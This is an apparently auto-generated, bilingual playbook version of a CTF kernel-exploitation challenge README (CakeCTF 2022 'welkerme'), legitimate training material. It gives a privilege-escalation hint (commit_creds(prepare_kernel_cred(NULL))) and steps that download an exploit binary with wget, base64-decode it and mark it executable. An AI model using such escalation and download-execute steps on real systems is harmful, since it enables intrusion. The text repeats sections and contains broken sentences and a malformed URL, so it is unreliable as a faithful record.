# welkerme

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DDD0BCC93495FC6A`
> Repository: sajjadium/ctf-archives
> Original path: ctfs/CakeCTF/2022/pwn/welkerme/README.ja.md
> Source: https://github.com/sajjadium/ctf-archives/blob/39d1e8aae2d41a7424265874ec97f6c64f8f20f1/ctfs/CakeCTF/2022/pwn/welkerme/README.ja.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Ctfs
**Difficulty:** 

## Description

You can also debug QEMU. First, run the VM by you can change it by changing the last line of debug.sh.

## Concept

You can also debug QEMU. First, run the VM by you can change it by changing the last line of debug.sh.

## Objective

Reproduce the documented solution for welkerme and recover the flag.

## Prerequisites

- Install qemu, cpio, and some developer tools.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- セットアップ
- 起動
- デバッグ
- デバッグ (command 2)
- Run
- Debug
- Debug (command 2)
- Developing Exploit

## Tools

curl, wget, netcat, gdb, file

## Phases

### analysis: セットアップ

qemu, cpioと開発者ツールをインストールしてください。

**Expected:** # apt install qemu-system cpio gcc gdb make

### analysis: 起動

次のコマンドでVMを起動できます。

```bash
make run
```

### analysis: デバッグ

QEMUのデバッグも可能です。まず、VMを debug.shの最終行を変更することで番号を変えられます。

```bash
make debug
```

### analysis: デバッグ (command 2)

QEMUのデバッグも可能です。まず、VMを debug.shの最終行を変更することで番号を変えられます。

```bash
gdb
gdb> target remote localhost:12345
```

### analysis: エクスプロイトの開発

このOSは脆弱なカーネルモジュールを実行しています。 module_ioctlをチェックすると良いかも...？ exploit.cを改造してエクスプロイトを完成させてください。

**Expected:** [ welkerme - CakeCTF 2022 ]
/ $ lsmod
Module                  Size  Used by    Tainted: G  
driver                 16384  0

### analysis: Proof-of-Work

まず、Proof-of-Workを解く必要があります。 hashcashを持っていない場合はインストールしてください。

```bash
nc pwn2.2022.cakectf.com 9999
hashcash -mb26 x3.lIBh9s
hashcash token:
```

**Expected:** # apt install hashcash
...
$ hashcash -mb26 x3.lIBh9s
hashcash token: <REDACTED_SECRET>
hashcash -mb26 x3.lIBh9s  5.79s user 0.00s system 99% cpu 5.797 total

### analysis: Proof-of-Work (command 2)

まず、Proof-of-Workを解く必要があります。 hashcashを持っていない場合はインストールしてください。

```bash
nc pwn2.2022.cakectf.com 9999
hashcash -mb26 x3.lIBh9s
hashcash token:
<REDACTED_SECRET>
...
```

**Expected:** # apt install hashcash
...
$ hashcash -mb26 x3.lIBh9s
hashcash token: <REDACTED_SECRET>
hashcash -mb26 x3.lIBh9s  5.79s user 0.00s system 99% cpu 5.797 total

### analysis: エクスプロイトの転送

自分のサーバーを持っている方は、サーバーからエクスプロイトをダウンロードしてください。 （HTTPのみに対応！） 自分のサーバーを持っていない方は、sprungeや termbinなどを利用できます。 まず、サーバーにあなたのエクスプロイトをアップロードしてください。 また、termbinは小さいサイズのファイルしか受け付けません。termbinを使う場合、musl-gccを使って小さいバイナリを作れます。 アップロードが完了したら、生成されたURLからエクスプロイトをダウンロードできます。

Documented artifact:
/ $ cd /tmp
/tmp $ wget http:///exploit

### analysis: エクスプロイトの転送 (command 2)

自分のサーバーを持っている方は、サーバーからエクスプロイトをダウンロードしてください。 （HTTPのみに対応！） 自分のサーバーを持っていない方は、sprungeや termbinなどを利用できます。 まず、サーバーにあなたのエクスプロイトをアップロードしてください。 また、termbinは小さいサイズのファイルしか受け付けません。termbinを使う場合、musl-gccを使って小さいバイナリを作れます。 アップロードが完了したら、生成されたURLからエクスプロイトをダウンロードできます。

Documented artifact:
# sprunge
$ base64 exploit | curl -F 'sprunge=<-' http://sprunge.us
http://sprunge.us/XXXXXX

# termbin (File size must be small enough)
$ base64 exploit | nc termbin.com 9999
https://termbin.com/YYYY

### analysis: エクスプロイトの転送 (command 3)

自分のサーバーを持っている方は、サーバーからエクスプロイトをダウンロードしてください。 （HTTPのみに対応！） 自分のサーバーを持っていない方は、sprungeや termbinなどを利用できます。 まず、サーバーにあなたのエクスプロイトをアップロードしてください。 また、termbinは小さいサイズのファイルしか受け付けません。termbinを使う場合、musl-gccを使って小さいバイナリを作れます。 アップロードが完了したら、生成されたURLからエクスプロイトをダウンロードできます。

Documented artifact:
/ $ cd /tmp

# sprunge
/tmp $ wget http://sprunge.us/XXXXXX -O exploit.b64
/tmp $ base64 -d exploit.b64 > exploit
/tmp $ chmod +x exploit

# termbin (httpsをhttpに変えること！)
/tmp $ wget http://termbin.com/YYYY -O exploit.b64
/tmp $ base64 -d exploit.b64 > exploit
/tmp $ chmod +x exploit

### analysis: ヒント

exploit.cの関数funcは、CMD_EXECによってカーネル空間で実行されています。 基本的に、権限昇格のためにカーネル空間で次のコードを実行させたいです。 commit_creds(cred)は認証情報を呼び出し元プロセスに設定します。 各関数のアドレスは/proc/kallsyncに記載されています。（デバッグモードを使用してください）

```c
commit_creds(prepare_kernel_cred(NULL));
```

**Expected:** / # grep commit_creds /proc/kallsyms 
ffffffff81072540 T commit_creds

### analysis: Run

You can run VM with the following command:

```bash
make run
```

### analysis: Debug

You can also debug QEMU. First, run the VM by you can change it by changing the last line of debug.sh.

```bash
make debug
```

### analysis: Debug (command 2)

You can also debug QEMU. First, run the VM by you can change it by changing the last line of debug.sh.

```bash
gdb
gdb> target remote localhost:12345
```

### exploitation: Developing Exploit

The OS is running a vulnerable kernel module. Probably you should check module_ioctl function :) Edit exploit.c to develop your exploit.

**Expected:** [ welkerme - CakeCTF 2022 ]
/ $ lsmod
Module                  Size  Used by    Tainted: G  
driver                 16384  0

### analysis: Proof-of-Work

You will be asked to solve a Proof-of-Work first. Install hashcash if you don't have one.

```bash
nc pwn2.2022.cakectf.com 9999
hashcash -mb26 x3.lIBh9s
hashcash token:
```

**Expected:** # apt install hashcash
...
$ hashcash -mb26 x3.lIBh9s
hashcash token: <REDACTED_SECRET>
hashcash -mb26 x3.lIBh9s  5.79s user 0.00s system 99% cpu 5.797 total

### analysis: Proof-of-Work (command 2)

You will be asked to solve a Proof-of-Work first. Install hashcash if you don't have one.

```bash
nc pwn2.2022.cakectf.com 9999
hashcash -mb26 x3.lIBh9s
hashcash token:
<REDACTED_SECRET>
...
```

**Expected:** # apt install hashcash
...
$ hashcash -mb26 x3.lIBh9s
hashcash token: <REDACTED_SECRET>
hashcash -mb26 x3.lIBh9s  5.79s user 0.00s system 99% cpu 5.797 total

### exploitation: Sending Your Exploit

If you have your own server, you can simply download your exploit from your server. (HTTP only!) If you don't have your own server, you may use sprunge or termbin. First, upload your exploit to the server. Also, be noted that termbin only accepts small files. You can use musl-gcc to make a small binary if you choose to use termbin. After finishing upload, you can download the exploit from the URL generated.

Documented artifact:
/ $ cd /tmp
/tmp $ wget http:///exploit

### exploitation: Sending Your Exploit (command 2)

If you have your own server, you can simply download your exploit from your server. (HTTP only!) If you don't have your own server, you may use sprunge or termbin. First, upload your exploit to the server. Also, be noted that termbin only accepts small files. You can use musl-gcc to make a small binary if you choose to use termbin. After finishing upload, you can download the exploit from the URL generated.

Documented artifact:
# sprunge
$ base64 exploit | curl -F 'sprunge=<-' http://sprunge.us
http://sprunge.us/XXXXXX

# termbin (File size must be small enough)
$ base64 exploit | nc termbin.com 9999
https://termbin.com/YYYY

### exploitation: Sending Your Exploit (command 3)

If you have your own server, you can simply download your exploit from your server. (HTTP only!) If you don't have your own server, you may use sprunge or termbin. First, upload your exploit to the server. Also, be noted that termbin only accepts small files. You can use musl-gcc to make a small binary if you choose to use termbin. After finishing upload, you can download the exploit from the URL generated.

Documented artifact:
/ $ cd /tmp

# sprunge
/tmp $ wget http://sprunge.us/XXXXXX -O exploit.b64
/tmp $ base64 -d exploit.b64 > exploit
/tmp $ chmod +x exploit

# termbin (Change https to http!)
/tmp $ wget http://termbin.com/YYYY -O exploit.b64
/tmp $ base64 -d exploit.b64 > exploit
/tmp $ chmod +x exploit

## Source

- Repository: `sajjadium/ctf-archives`
- Path: `ctfs/CakeCTF/2022/pwn/welkerme/README.ja.md`
- Commit: `39d1e8aae2d41a7424265874ec97f6c64f8f20f1`
- URL: https://github.com/sajjadium/ctf-archives/blob/39d1e8aae2d41a7424265874ec97f6c64f8f20f1/ctfs/CakeCTF/2022/pwn/welkerme/README.ja.md
- Source: https://github.com/sajjadium/ctf-archives/blob/39d1e8aae2d41a7424265874ec97f6c64f8f20f1/ctfs/CakeCTF/2022/pwn/welkerme/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
